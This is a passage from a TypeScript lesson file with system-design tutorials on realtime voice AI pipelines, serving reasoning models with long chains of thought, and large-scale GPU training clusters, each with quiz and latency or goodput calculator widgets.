/**
 * System Design - Level 11 Frontier AI Systems Extension.
 *
 * Exports four 2026 frontier AI systems lessons split across Module 2
 * (LLM & Generative AI Systems) and Module 6 (Agent Platforms & Tool Boundaries):
 *   - sd-l11-realtime-voice-ai
 *   - sd-l11-reasoning-test-time-compute
 *   - sd-l11-large-scale-training-clusters
 *   - sd-l11-sandboxed-code-execution
 */
import type { DesignLesson } from "@/lib/tutorials/types"

const realtimeVoiceAiTeach = `
## Why sub-500ms voice breaks turn-based HTTP pipelines

Human conversation pauses sit between 200ms and 500ms. Cross roughly 700ms and callers assume the connection dropped, repeat themselves, and collide with the delayed reply. Classic request-response AI pipelines record an entire utterance, upload audio over HTTP, run batch transcription, wait for a full LLM completion, and synthesize a whole clip before playback starts. That serial path easily takes 3 to 5 seconds.

Production voice platforms such as OpenAI Realtime, LiveKit Agents, and Sierra hit sub-500ms turn latency by streaming every stage over **WebRTC** at the client edge. WebRTC carries Opus audio over UDP and SRTP with ICE NAT traversal and adaptive jitter buffers. Unlike TCP-backed WebSockets, a single dropped packet on congested cellular radio is masked with packet-loss concealment rather than stalling later audio frames behind retransmissions.

Two serving architectures dominate voice agents: **cascaded streaming pipelines** (\`WebRTC -> VAD -> Streaming ASR -> Streaming LLM -> Streaming TTS\`) and **native speech-to-speech (S2S) models**. Cascaded pipelines let teams mix best-in-class speech, LLM, and voice providers while auditing exact text transcripts and deterministic tool arguments. Native S2S models consume and emit audio tokens directly, cutting pipeline hops and preserving vocal tone or laughter, at the cost of tighter provider lock-in and less transparent intermediate transcripts.

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "voice-webrtc-vs-websocket",
  "prompt": "A mobile voice assistant runs over flaky LTE where 2% of packets drop. The team switches the client-to-edge audio link from WebSockets to WebRTC. Which transport failure disappears?",
  "options": [
    {
      "label": "Encryption overhead on audio packets",
      "feedback": "WebRTC mandates DTLS-SRTP encryption on every media stream, so cryptographic framing remains present."
    },
    {
      "label": "Head-of-line stalls waiting for lost TCP frames",
      "correct": true,
      "feedback": "Right. TCP holds newer audio frames in the receive buffer until an older lost segment is retransmitted, creating multi-hundred-millisecond freezes. WebRTC over UDP drops or conceals stale packets so live speech stays current."
    },
    {
      "label": "The need for server-side voice activity detection and turn endpointing",
      "feedback": "Transport choice affects packet delivery and jitter, not deciding when a caller has finished speaking."
    }
  ]
}
\`\`\`

## Budgeting every millisecond from mouth to ear

Because cascaded stages stream concurrently, total mouth-to-ear turn latency is not the sum of full-utterance runtimes; it is the sum of each stage's first-usable-output delay. As soon as streaming ASR emits a final transcript and the endpointing detector fires, the LLM begins prefill, yields its first sentence chunk to streaming TTS, and TTS emits the first 20ms PCM audio frame to the WebRTC track. One slow link in that chain breaks the 500ms budget immediately.

![Sub-500ms streaming voice AI pipeline: WebRTC audio, VAD with streaming STT, LLM first-token streaming, and streaming TTS overlap concurrently while a barge-in interrupt path flushes playback instantly](/images/learn/system-design/ai-realtime-voice-pipeline.svg)

\`\`\`cswidget
{
  "type": "calc",
  "title": "Voice AI Mouth-to-Ear Latency Budget",
  "predictPrompt": {
    "question": "With 160ms ASR finalization, 250ms LLM TTFT, 120ms TTS TTFB, and 60ms network RTT, how close is a cascaded voice agent to the 500ms conversational ceiling?",
    "options": [
      "Comfortably under 500ms with roughly 150ms to spare",
      "Just over target at 590ms, leaving a 90ms gap to cut",
      "Over 1,200ms because each stage waits for full audio"
    ]
  },
  "workedExample": "At the default settings (160ms ASR + 250ms LLM TTFT + 120ms TTS TTFB + 60ms RTT), total mouth-to-ear turn latency is 590ms, which sits 90ms over the 500ms conversational ceiling. Notice that LLM TTFT is the largest single lever: trimming LLM TTFT from 250ms to 150ms via prompt caching and regional co-location drops total turn latency to 490ms and closes the gap to 0ms. Conversely, letting LLM TTFT spike to 600ms pushes turn latency to 940ms regardless of how fast TTS is.",
  "inputs": [
    {
      "kind": "slider",
      "id": "asr_ms",
      "label": "Streaming ASR + endpointing",
      "min": 80,
      "max": 400,
      "scale": "linear",
      "step": 20,
      "initial": 160,
      "unit": "ms"
    },
    {
      "kind": "slider",
      "id": "llm_ttft_ms",
      "label": "LLM time-to-first-token (TTFT)",
      "min": 100,
      "max": 900,
      "scale": "linear",
      "step": 50,
      "initial": 250,
      "unit": "ms"
    },
    {
      "kind": "slider",
      "id": "tts_ttfb_ms",
      "label": "Streaming TTS time-to-first-byte",
      "min": 60,
      "max": 350,
      "scale": "linear",
      "step": 10,
      "initial": 120,
      "unit": "ms"
    },
    {
      "kind": "slider",
      "id": "network_rtt_ms",
      "label": "WebRTC RTT + jitter buffer",
      "min": 20,
      "max": 250,
      "scale": "linear",
      "step": 10,
      "initial": 60,
      "unit": "ms"
    }
  ],
  "outputs": [
    {
      "id": "total_turn_ms",
      "label": "Total mouth-to-ear turn latency",
      "expr": "asr_ms + llm_ttft_ms + tts_ttfb_ms + network_rtt_ms",
      "format": "number",
      "unit": "ms",
      "sparkline": { "over": "llm_ttft_ms" }
    },
    {
      "id": "over_500ms_gap",
      "label": "Latency over 500ms ceiling",
      "expr": "max(0, total_turn_ms - 500)",
      "format": "number",
      "unit": "ms over"
    }
  ],
  "caption": "Every streaming stage contributes its first-output delay linearly. Slide LLM TTFT or ASR endpointing to see how quickly a single slow hop pushes turns past 500ms."
}
\`\`\`

## Semantic endpointing and clean barge-in cancellation

Simple energy-based **VAD (Voice Activity Detection)** forces a bad tradeoff. A 200ms silence threshold interrupts callers who pause mid-sentence to recall an order number, whereas an 800ms threshold adds sluggish dead air to every turn. Production systems layer a lightweight **semantic end-of-turn (EOT) model** over partial ASR text and prosodic cues: incomplete clauses extend the wait window, while completed questions commit immediately.

**Barge-in (interruption handling)** is the sharpest engineering edge case. When VAD detects caller speech while the agent is talking, the orchestrator must cancel three things in lockstep: flush queued TTS frames and clear the client WebRTC playback buffer, abort the in-flight LLM stream, and roll back the stored assistant message to the exact word offset actually played to the caller's ear.

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "voice-barge-in-context",
  "prompt": "A caller interrupts a 6-second spoken answer at second 2. The server flushes the TTS audio buffer instantly, but keeps all 6 seconds of generated assistant text in conversation history. What goes wrong next?",
  "options": [
    {
      "label": "The WebRTC jitter buffer overflows on reconnect",
      "feedback": "Flushing the audio buffer already cleared outbound frames, so the media transport stays healthy."
    },
    {
      "label": "The LLM assumes the caller heard unspoken sentences",
      "correct": true,
      "feedback": "Right. Without truncating assistant history to the playout timestamp actually delivered, the model references policy details or confirmation numbers that never reached the caller's speaker."
    },
    {
      "label": "The streaming ASR decoder rejects the caller's interruption audio frames",
      "feedback": "ASR only transcribes inbound microphone audio; stale assistant transcript entries corrupt LLM dialogue state rather than speech recognition."
    }
  ]
}
\`\`\`

## Speculative tool calls and latency masking

External CRM or database queries take 300ms to 1,500ms, blowing past conversational budgets if run synchronously after turn commit. Voice orchestrators mask tool latency using three techniques: streaming a brief natural filler phrase while executing the tool asynchronously, running **speculative read-only prefetch** from stable partial ASR hypotheses before final EOT (strictly limited to idempotent reads, never mutations), and co-locating the agent worker in the same region as the WebRTC SFU and model endpoint.

\`\`\`cswidget
{
  "type": "check",
  "kind": "classify",
  "id": "voice-pipeline-component-jobs",
  "prompt": "Assign each voice-agent mechanism to its primary architectural responsibility.",
  "buckets": [
    "Transport & latency masking",
    "Turn control & dialogue state"
  ],
  "items": [
    {
      "label": "WebRTC ICE traversal and adaptive jitter buffer",
      "bucket": "Transport & latency masking",
      "feedback": "Keeps low-latency UDP media flowing across NATs and cellular packet jitter."
    },
    {
      "label": "Speculative read-only CRM lookup on partial ASR",
      "bucket": "Transport & latency masking",
      "feedback": "Warms read results before turn end so tool execution overlaps with caller speech."
    },
    {
      "label": "Semantic end-of-turn (EOT) classifier",
      "bucket": "Turn control & dialogue state",
      "feedback": "Distinguishes a thinking pause from a completed turn before committing LLM generation."
    },
    {
      "label": "Playout-offset transcript truncation on barge-in",
      "bucket": "Turn control & dialogue state",
      "feedback": "Rewinds conversation history to the last spoken word the caller actually heard."
    }
  ]
}
\`\`\`

**Recap:** hit sub-500ms voice turns by terminating client audio on WebRTC, streaming every stage concurrently, choosing cascaded vs native S2S based on auditability and prosody needs, guarding barge-in with playout-offset history truncation, and limiting speculative prefetches strictly to read-only lookups.

**Sources:** [OpenAI Realtime API guide](https://platform.openai.com/docs/guides/realtime) · [LiveKit Agents architecture](https://docs.livekit.io/agents/) · [RFC 8825, WebRTC overview](https://www.rfc-editor.org/rfc/rfc8825.html)
`.trim()

const reasoningTestTimeComputeTeach = `
## Why reasoning models break 30-second HTTP gateways

Standard chat models stream their first visible token within a second and complete within 10 seconds. Frontier reasoning models such as OpenAI o3, DeepSeek-R1, and Claude Extended Thinking trade wall-clock time for accuracy by spending **test-time compute** on long internal chain-of-thought (CoT) traces before answering. Depending on task difficulty, a single turn can finish in 8 seconds or think for 6 minutes.

Synchronous HTTP request-response gateways fail under that variance. Reverse proxies, API gateways, and CDNs enforce 30-to-60-second idle timeouts, mobile browsers drop background sockets, and automatic HTTP retries re-submit already-running reasoning requests, multiplying GPU spend while burning duplicate tokens.

Production architectures decouple submission from observation. \`POST /runs\` authenticates the caller, checks an idempotency key, writes a durable job record, and returns \`202 Accepted\` with a \`run_id\`. Reasoning workers execute asynchronously and append numbered events (status heartbeats, reasoning summaries, tool calls, final answer tokens) to a durable event log such as Redis Streams or Kafka. Clients subscribe over **resumable SSE** using \`Last-Event-ID\`, surviving network drops and tab reloads with zero recomputation.

\`\`\`csdiagram
{
  "type": "pipeline",
  "title": "Asynchronous durable reasoning execution path",
  "stages": [
    {
      "label": "POST /runs (202)",
      "note": "Validate auth + idempotency key; persist job"
    },
    {
      "label": "Difficulty router",
      "note": "Pick fast model, bounded CoT, or Best-of-N tier"
    },
    {
      "label": "Reasoning worker",
      "note": "Stream CoT + answer under hard token/time caps"
    },
    {
      "label": "Append-only event log",
      "note": "Persist offset-indexed heartbeats and token chunks"
    },
    {
      "label": "Resumable SSE",
      "note": "Replay from Last-Event-ID on client reconnect"
    }
  ],
  "highlight": [
    "POST /runs (202)",
    "Append-only event log",
    "Resumable SSE"
  ],
  "caption": "Separating job submission from an offset-indexed event log prevents gateway timeouts and browser reconnects from re-triggering multi-minute reasoning rollouts."
}
\`\`\`

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "reasoning-sync-retry-storm",
  "prompt": "A synchronous load balancer with a 60-second idle timeout and 2 automatic retries fronts a reasoning endpoint whose median response takes 85 seconds. What happens under steady traffic?",
  "options": [
    {
      "label": "Requests queue cleanly and finish at 85 seconds",
      "feedback": "The proxy terminates each socket at 60 seconds before the first answer arrives, so callers never see the completed response."
    },
    {
      "label": "Retries launch duplicate rollouts and exhaust GPUs",
      "correct": true,
      "feedback": "Right. Every request times out at 60 seconds and retries twice, tripling active multi-minute rollouts on the inference fleet while still returning 504 errors to users."
    },
    {
      "label": "The model automatically shrinks its chain-of-thought length to fit inside the proxy timeout",
      "feedback": "An upstream proxy timeout kills the HTTP connection without signaling the reasoning decoder to truncate its thinking budget early."
    }
  ]
}
\`\`\`

## KV-cache pressure during long chain-of-thought rollouts

Unlike RAG workloads with large inputs and short replies, reasoning runs generate 16k to 64k output tokens per request. Every thinking token expands the sequence's **KV cache** in GPU HBM and pins that memory for minutes instead of seconds. Holding slots 20x longer cuts effective concurrency and triggers scheduler **preemption thrashing**, where active requests are repeatedly evicted to host RAM or recomputed to free blocks.

Serving fleets control this by isolating long-CoT reasoning pools from short interactive chat pools, quantizing KV caches (FP8/INT8) to pack more concurrent sequences per GPU, and stripping raw internal thinking tokens from saved conversation history after a turn completes so follow-up turns do not re-prefill dead scratchpads.

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "reasoning-kv-preemption",
  "prompt": "A team places 32k-token reasoning jobs and 250-token chat turns on one shared GPU pool. Chat p95 latency spikes even though GPU compute FLOPs sit at 45%. What is the primary bottleneck?",
  "options": [
    {
      "label": "Network egress saturating on short chat JSON payloads",
      "feedback": "250-token text replies consume kilobytes per second, nowhere near modern datacenter NIC limits."
    },
    {
      "label": "Long-lived KV caches exhausting HBM and forcing preemptions",
      "correct": true,
      "feedback": "Right. Multi-minute reasoning rollouts pin large KV blocks in HBM, leaving no room for incoming chat batches and triggering costly swap-out or recomputation stalls."
    },
    {
      "label": "Tokenizer CPU threads blocking on 250-token chat input strings",
      "feedback": "Tokenizing short chat prompts takes microseconds on CPU and cannot explain multi-second GPU scheduling stalls."
    }
  ]
}
\`\`\`

\`\`\`cswidget
{
  "type": "calc",
  "title": "Long CoT KV-Cache Concurrency & Best-of-N Budget",
  "predictPrompt": {
    "question": "On an 8x H100 node with 570 GB of free KV-cache HBM running Best-of-4 rollouts at 16,000 thinking tokens each (320 KB/tok, 80 tok/s), how many reasoning jobs fit concurrently?",
    "options": [
      "Over 200 jobs because GPUs decode tokens in parallel",
      "27 concurrent jobs, each pinning 5.12 GB per rollout for 200 s",
      "Fewer than 5 jobs because each rollout needs 100 GB of HBM"
    ]
  },
  "workedExample": "At 16,000 thinking tokens and 320 KB/tok (BF16 70B), one rollout pins 5.12 GB of KV cache and runs for 200 s at 80 tok/s (already far past a 30 s HTTP timeout). Best-of-4 bills 64K tokens and multiplies memory 4x to 20.48 GB per job, capping an 8x H100 node (570 GB free KV HBM) at 27 concurrent jobs. Slide thinking tokens to 64,000 and concurrency collapses to 6 jobs; switch KV precision to FP8 (160 KB/tok) and concurrency doubles to 55 jobs.",
  "inputs": [
    {
      "kind": "slider",
      "id": "think_tok",
      "label": "Thinking tokens per rollout",
      "min": 2000,
      "max": 64000,
      "scale": "linear",
      "step": 2000,
      "initial": 16000,
      "unit": "tokens"
    },
    {
      "kind": "slider",
      "id": "best_of_n",
      "label": "Best-of-N parallel rollouts",
      "min": 1,
      "max": 16,
      "scale": "linear",
      "step": 1,
      "initial": 4,
      "unit": "rollouts"
    },
    {
      "kind": "slider",
      "id": "tok_per_sec",
      "label": "Decode throughput per rollout",
      "min": 30,
      "max": 150,
      "scale": "linear",
      "step": 10,
      "initial": 80,
      "unit": "tok/s"
    },
    {
      "kind": "select",
      "id": "kv_kb_tok",
      "label": "KV cache per token",
      "options": [
        { "label": "160 KB/tok (FP8 KV)", "value": 160 },
        { "label": "320 KB/tok (BF16 70B)", "value": 320 },
        { "label": "640 KB/tok (BF16 frontier)", "value": 640 }
      ],
      "initial": 1
    },
    {
      "kind": "select",
      "id": "hbm_gb",
      "label": "Free KV-cache HBM pool",
      "options": [
        { "label": "570 GB (8x H100 node)", "value": 570 },
        { "label": "1,140 GB (8x H200 node)", "value": 1140 }
      ],
      "initial": 0
    }
  ],
  "outputs": [
    {
      "id": "kv_per_rollout_bytes",
      "label": "KV memory per rollout",
      "expr": "think_tok * kv_kb_tok * 1000",
      "format": "bytes"
    },
    {
      "id": "concurrent_jobs",
      "label": "Max concurrent reasoning jobs",
      "expr": "floor(hbm_gb * 1000000000 / (kv_per_rollout_bytes * best_of_n))",
      "format": "number",
      "unit": "jobs",
      "sparkline": { "over": "think_tok" }
    },
    {
      "id": "wall_sec",
      "label": "Wall-clock rollout latency",
      "expr": "round(think_tok / tok_per_sec)",
      "format": "number",
      "unit": "s"
    },
    {
      "id": "total_billed_tok",
      "label": "Total thinking tokens billed",
      "expr": "think_tok * best_of_n",
      "format": "compact",
      "unit": "tokens"
    }
  ],
  "caption": "Long CoT rollouts pin HBM for minutes instead of seconds. Sweep thinking length, Best-of-N, and FP8 KV quantization to see why reasoning fleets need isolated pools and async job APIs."
}
\`\`\`

## Adaptive difficulty routing and Best-of-N verification

Spending 30,000 thinking tokens on a trivial lookup wastes budget and hurts UX. Production platforms deploy **adaptive difficulty routing**: a lightweight classifier or fast first-pass model handles routine prompts directly, routes ambiguous tasks to a bounded reasoning effort tier, and reserves **Best-of-N parallel sampling** for hard problems paired with an objective **verifier** (unit tests, compiler checks, SQL execution, or a learned reward model).

![Adaptive test-time compute routing: simple prompts take a sub-second fast model path while hard queries enter an async reasoning pool with Best-of-N rollouts, token-budget circuit breakers, and verification](/images/learn/system-design/ai-reasoning-compute-router.svg)

\`\`\`csdiagram
{
  "type": "table",
  "columns": [
    "Compute mode",
    "Latency shape",
    "Token cost",
    "Best fit",
    "Main failure mode"
  ],
  "rows": [
    [
      "Direct fast model",
      "0.5-3 s",
      "1x baseline",
      "Formatting, lookups, simple Q&A",
      "Shallow errors on multi-step logic"
    ],
    [
      "Bounded CoT reasoning",
      "10-90 s",
      "5-15x",
      "Debugging, architecture, complex analysis",
      "Runaway verification loops without token cap"
    ],
    [
      "Best-of-N + verifier",
      "15-120 s (parallel)",
      "N x reasoning",
      "Code patches, math proofs, schema migrations",
      "Weak verifier selects plausible wrong candidate"
    ],
    [
      "Adaptive cascade",
      "Bimodal (fast + deep)",
      "Weighted blend",
      "Mixed production workloads with clear difficulty tiers",
      "Miscalibrated router under-routes hard queries"
    ]
  ],
  "highlightCols": [
    "Main failure mode"
  ],
  "caption": "Match test-time compute to verifiability and difficulty instead of paying maximum reasoning cost on every request."
}
\`\`\`

## Token-budget circuit breakers and runaway loops

Unbounded reasoning models occasionally get stuck in repetitive self-doubt loops that burn tens of thousands of tokens without progress. Robust workers attach three hard governors to every rollout: a per-request **thinking-token budget**, a **wall-clock deadline**, and a **repetition watchdog** detecting cyclic n-grams or stalled tool calls. When any breaker trips, the worker injects an explicit wrap-up stop sequence so the model summarizes its best partial answer instead of failing empty.

\`\`\`cswidget
{
  "type": "check",
  "kind": "classify",
  "id": "reasoning-control-layer",
  "prompt": "Match each reliability control to the layer that owns it in a reasoning-model backend.",
  "buckets": [
    "Async gateway & event log",
    "Scheduler & budget governor"
  ],
  "items": [
    {
      "label": "Idempotency key on POST /runs returning 202",
      "bucket": "Async gateway & event log",
      "feedback": "Prevents duplicate reasoning jobs when clients retry after mobile network drops."
    },
    {
      "label": "SSE replay via Last-Event-ID cursor",
      "bucket": "Async gateway & event log",
      "feedback": "Resumes streaming progress and tokens across browser reconnects without recomputing."
    },
    {
      "label": "Isolated GPU pool with FP8 KV-cache quantization",
      "bucket": "Scheduler & budget governor",
      "feedback": "Stops long-CoT HBM consumption from preempting short interactive chat turns."
    },
    {
      "label": "Hard thinking-token ceiling with graceful wrap-up stop",
      "bucket": "Scheduler & budget governor",
      "feedback": "Breaks repetitive verification loops before they drain tenant quota or time out empty."
    }
  ]
}
\`\`\`

**Recap:** move reasoning models behind async job queues and resumable event logs, isolate long-CoT KV caches from short-turn chat pools, route by difficulty and verifier availability, and enforce hard token and wall-clock circuit breakers on every rollout.

**Sources:** [DeepSeek-R1 technical report](https://arxiv.org/abs/2501.12948) · [Scaling LLM test-time compute optimally](https://arxiv.org/abs/2408.03314) · [Anthropic extended thinking guide](https://docs.anthropic.com/en/docs/build-with-claude/extended-thinking) · [OpenAI reasoning models guide](https://platform.openai.com/docs/guides/reasoning)
`.trim()

const largeScaleTrainingClustersTeach = `
## Matching 4D parallelism to interconnect physics

Training a frontier model requires storing weights, gradients, optimizer states, and activations totaling terabytes, far beyond one GPU's 80 to 192 GB HBM. The central rule of distributed training comes from hardware bandwidth: **NVLink inside an 8-GPU host** moves ~900 GB/s bidirectional per GPU, while **InfiniBand or RoCE RDMA across hosts** delivers ~50 to 100 GB/s per NIC, roughly a 10x cliff.

Modern clusters map four parallelism axes onto that hierarchy (4D parallelism). **Tensor Parallelism (TP)** splits matrix multiplications inside every transformer layer and runs two synchronous all-reduces per block, so TP must stay inside one NVLink domain. **Context Parallelism (CP)** shards ultra-long training sequences across GPUs using ring attention so activation memory does not explode. **Pipeline Parallelism (PP)** places layer stages across nodes using interleaved microbatches to amortize pipeline bubbles over slower cross-node links. **Data Parallelism (DP / FSDP / ZeRO)** shards optimizer states and weights across replicas, overlapping gradient reduce-scatter with the backward pass.

![Matching 4D distributed training parallelism to interconnect bandwidth: tensor parallelism stays inside each 8-GPU NVLink domain, pipeline and data parallelism span InfiniBand across nodes, and async checkpoints drain to object storage without stalling steps](/images/learn/system-design/ai-training-4d-parallelism.svg)

\`\`\`csdiagram
{
  "type": "table",
  "columns": [
    "Axis",
    "What it shards",
    "Collective pattern",
    "Fabric required",
    "Main bottleneck"
  ],
  "rows": [
    [
      "Tensor (TP)",
      "Hidden weights inside each layer",
      "2x all-reduce per block (critical path)",
      "Intra-node NVLink only (<= 8 GPUs)",
      "Exposed sync latency across slow links"
    ],
    [
      "Context (CP)",
      "Long token sequences (e.g., 128k+)",
      "Ring key-value exchange across chunks",
      "NVLink or high-speed RDMA",
      "Load imbalance on causal attention masks"
    ],
    [
      "Pipeline (PP)",
      "Contiguous transformer layer stages",
      "Point-to-point activation sends",
      "Cross-node InfiniBand / RoCE",
      "Pipeline bubble idle time on small batches"
    ],
    [
      "Data / FSDP (DP)",
      "Batch samples + sharded params/optimizer",
      "All-gather + reduce-scatter overlapped",
      "Cross-node RDMA fabric",
      "Straggler rank stalling global step barrier"
    ]
  ],
  "highlightCols": [
    "Fabric required"
  ],
  "caption": "Place high-frequency synchronous collectives inside NVLink and reserve cross-node RDMA for point-to-point pipeline transfers and overlapped gradient reductions."
}
\`\`\`

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "training-tp-cross-node",
  "prompt": "An engineer increases Tensor Parallelism from 8 GPUs inside one NVLink server to 16 GPUs spanning two InfiniBand-linked servers to fit wider layers. What dominates training step time?",
  "options": [
    {
      "label": "Object-storage reads feeding the data loader",
      "feedback": "Token streaming from object storage is prefetched asynchronously on CPU and rarely gates GPU matrix compute."
    },
    {
      "label": "Per-layer all-reduce collectives stalled on cross-node links",
      "correct": true,
      "feedback": "Right. TP sits directly on the forward and backward critical path twice per transformer block; crossing from ~900 GB/s NVLink onto cross-node RDMA exposes communication latency on every layer."
    },
    {
      "label": "Host CPU scheduling overhead launching CUDA kernels across two Linux kernels",
      "feedback": "CUDA kernel launch latency is microseconds and is dwarfed by multi-millisecond inter-node collective stalls inside every transformer layer."
    }
  ]
}
\`\`\`

## Stragglers, Silent Data Corruption, and cluster goodput

Across 10,000+ GPUs, hardware failures occur daily. Because synchronous training advances at the pace of the slowest rank, one thermally throttled GPU, degraded optical cable, or noisy NIC slows the entire job. Even more destructive is **Silent Data Corruption (SDC)**: a defective ALU or unflagged bit-flip outputs slightly corrupted floats with no ECC crash, poisoning gradients and triggering irreversible loss spikes days later.

Training teams therefore track **effective training time ratio (goodput)** rather than peak TFLOPS. Production orchestrators run pre-flight burn-in checks, monitor per-rank NCCL barrier arrival skew to pinpoint stragglers automatically, execute periodic deterministic canary matmuls to detect SDC, and maintain hot-spare nodes that swap out bad hosts in minutes without human intervention.

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "training-sdc-vs-crash",
  "prompt": "Why do 10K-GPU cluster operators treat Silent Data Corruption (SDC) as a bigger threat to training goodput than an immediate GPU XID hardware crash?",
  "options": [
    {
      "label": "XID crashes never require checkpoint restarts",
      "feedback": "Hard GPU crashes still halt the synchronous job and force a swap plus checkpoint recovery, usually within minutes."
    },
    {
      "label": "Corrupted weights propagate silently across many checkpoints",
      "correct": true,
      "feedback": "Right. A hard crash alerts the scheduler immediately so recovery loses minutes; SDC leaves the job running while poisoning gradients, forcing teams to diagnose the bad node and roll back hours or days of compute."
    },
    {
      "label": "SDC permanently destroys the InfiniBand switches across the entire training pod",
      "feedback": "SDC corrupts numerical outputs inside a faulty compute or memory path; it damages model state rather than physically destroying network hardware."
    }
  ]
}
\`\`\`

\`\`\`cswidget
{
  "type": "calc",
  "title": "Cluster Scale, MTBF & Async Checkpointing Goodput",
  "predictPrompt": {
    "question": "On a 16,384-GPU job where each GPU has a 20,000-hour MTBF, checkpoints run every 30 min, and fault recovery takes 12 min, roughly what share of cluster time produces useful training steps?",
    "options": [
      "Over 95% because 20,000-hour GPU MTBF is over two years",
      "About 63% because fleet MTBF shrinks to 1.22 hours and each fault loses 27 min",
      "Under 15% because a GPU fails every few minutes"
    ]
  },
  "workedExample": "Even with a 20,000-hour per-GPU MTBF, dividing across 16,384 synchronous GPUs drops cluster MTBF to 1.22 hours. With 30-minute checkpoints (15 min average rollback) plus 12 min swap and restart time, each failure loses 27 min, leaving only 63.14% goodput. Cut checkpoints to 10 min via async host-RAM snapshots and recovery to 5 min via hot spares, and expected loss falls to 10 min per fault, lifting goodput to 86.35%.",
  "inputs": [
    {
      "kind": "slider",
      "id": "gpus",
      "label": "Synchronous cluster size",
      "min": 256,
      "max": 65536,
      "scale": "log",
      "initial": 16384,
      "unit": "GPUs"
    },
    {
      "kind": "slider",
      "id": "ckpt_interval_min",
      "label": "Checkpoint interval",
      "min": 5,
      "max": 120,
      "scale": "linear",
      "step": 5,
      "initial": 30,
      "unit": "min"
    },
    {
      "kind": "slider",
      "id": "recovery_min",
      "label": "Node swap + restart recovery",
      "min": 2,
      "max": 30,
      "scale": "linear",
      "step": 1,
      "initial": 12,
      "unit": "min"
    },
    {
      "kind": "select",
      "id": "gpu_mtbf_hrs",
      "label": "Per-GPU MTBF",
      "options": [
        { "label": "10,000 h (early burn-in)", "value": 10000 },
        { "label": "20,000 h (mature fleet)", "value": 20000 },
        { "label": "40,000 h (hardened fleet)", "value": 40000 }
      ],
      "initial": 1
    }
  ],
  "outputs": [
    {
      "id": "cluster_mtbf_hrs",
      "label": "Cluster MTBF (between faults)",
      "expr": "gpu_mtbf_hrs / gpus",
      "format": "number",
      "unit": "hours"
    },
    {
      "id": "expected_lost_min",
      "label": "Expected time lost per fault",
      "expr": "ckpt_interval_min / 2 + recovery_min",
      "format": "number",
      "unit": "min"
    },
    {
      "id": "goodput_frac",
      "label": "Effective training goodput",
      "expr": "max(0.05, 1 - (expected_lost_min / 60) / cluster_mtbf_hrs)",
      "format": "percent",
      "sparkline": { "over": "gpus" }
    }
  ],
  "caption": "Cluster MTBF shrinks inversely with GPU count. Sweep cluster size, checkpoint interval, and hot-spare recovery time to see why async host-RAM checkpoints are mandatory at 10K+ GPUs."
}
\`\`\`

## Async in-memory checkpointing and disaggregated RLVR

Writing a multi-terabyte model plus Adam optimizer checkpoint synchronously to object storage can pause a cluster for 10+ minutes per snapshot. Systems like MegaScale and PyTorch DCP split checkpointing into two steps: a sub-second **GPU-to-host-RAM copy** that unblocks the next training step immediately, followed by an **asynchronous background flush** from host RAM to parallel storage or S3. Healthy peer ranks can even serve recovery weights over RDMA after a single-node swap.

Post-training with **RLVR (Reinforcement Learning with Verifiable Rewards)** breaks uniform pretraining assumptions further. Generating 16 to 64 candidate solutions per prompt is autoregressive and memory-bandwidth bound with extreme tail lengths, grading them runs deterministic CPU sandboxes (compilers, unit tests, math checkers), and updating the policy via GRPO or PPO is compute-bound synchronous training. Colocating all three leaves training GPUs idle waiting for the slowest rollout. Modern RLVR stacks disaggregate **rollout engines** (vLLM/SGLang workers) from **learner workers** via a trajectory buffer, pushing refreshed policy weights back to rollout nodes over RDMA.

\`\`\`csdiagram
{
  "type": "topology",
  "title": "Disaggregated RLVR post-training cluster",
  "layout": "tb",
  "reveal": "all",
  "nodes": [
    { "id": "prompts", "label": "Prompt & task queue", "kind": "queue" },
    { "id": "rollout", "label": "Rollout GPU pool (vLLM / SGLang)", "kind": "service" },
    { "id": "verifier", "label": "CPU verifier sandboxes (tests / math)", "kind": "service" },
    { "id": "replay", "label": "Scored trajectory buffer", "kind": "queue" },
    { "id": "learner", "label": "Policy learner GPUs (GRPO / PPO)", "kind": "service" },
    { "id": "ckpt", "label": "Async host-RAM -> object store checkpoints", "kind": "db" }
  ],
  "edges": [
    { "from": "prompts", "to": "rollout", "kind": "async", "label": "sample N trajectories" },
    { "from": "rollout", "to": "verifier", "kind": "async", "label": "candidate outputs" },
    { "from": "verifier", "to": "replay", "kind": "async", "label": "binary rewards" },
    { "from": "replay", "to": "learner", "kind": "sync", "label": "packed training batches" },
    { "from": "learner", "to": "ckpt", "kind": "async", "label": "non-blocking flush" },
    { "from": "learner", "to": "rollout", "kind": "feedback", "label": "RDMA policy weight sync" }
  ],
  "groups": [
    { "id": "genplane", "label": "Rollout & verification plane (latency & tail-length bound)", "nodes": ["prompts", "rollout", "verifier"] },
    { "id": "trainplane", "label": "Policy learner & durability plane (FLOPs bound)", "nodes": ["replay", "learner", "ckpt"] }
  ],
  "caption": "Disaggregating rollout generation from policy updates prevents long-tail generations and CPU test suites from stalling learner GPUs, while RDMA weight broadcasts close the loop."
}
\`\`\`

\`\`\`cswidget
{
  "type": "check",
  "kind": "classify",
  "id": "training-plane-responsibilities",
  "prompt": "Classify each mechanism by whether it solves pretraining cluster reliability or RLVR post-training architecture.",
  "buckets": [
    "Pretraining fabric & recovery",
    "RLVR post-training pipeline"
  ],
  "items": [
    {
      "label": "Confining Tensor Parallelism to 8-GPU NVLink domains",
      "bucket": "Pretraining fabric & recovery",
      "feedback": "Keeps high-frequency layer all-reduces off slower cross-node InfiniBand links."
    },
    {
      "label": "GPU-to-host-RAM snapshotting with background S3 flush",
      "bucket": "Pretraining fabric & recovery",
      "feedback": "Cuts checkpoint stall time from minutes to under a second while keeping durable snapshots."
    },
    {
      "label": "Deterministic CPU test sandboxes assigning binary rewards",
      "bucket": "RLVR post-training pipeline",
      "feedback": "Scores candidate code or math trajectories objectively without relying on a reward model."
    },
    {
      "label": "Disaggregating vLLM rollout pools from GRPO learner GPUs",
      "bucket": "RLVR post-training pipeline",
      "feedback": "Stops long-tail autoregressive samples from starving synchronous policy gradient steps."
    }
  ]
}
\`\`\`

**Recap:** align 4D parallelism with NVLink vs RDMA bandwidth cliffs, protect goodput with straggler attribution, SDC canary checks, and async host-RAM checkpoints, and disaggregate rollout generation, verification, and policy learning in RLVR clusters.

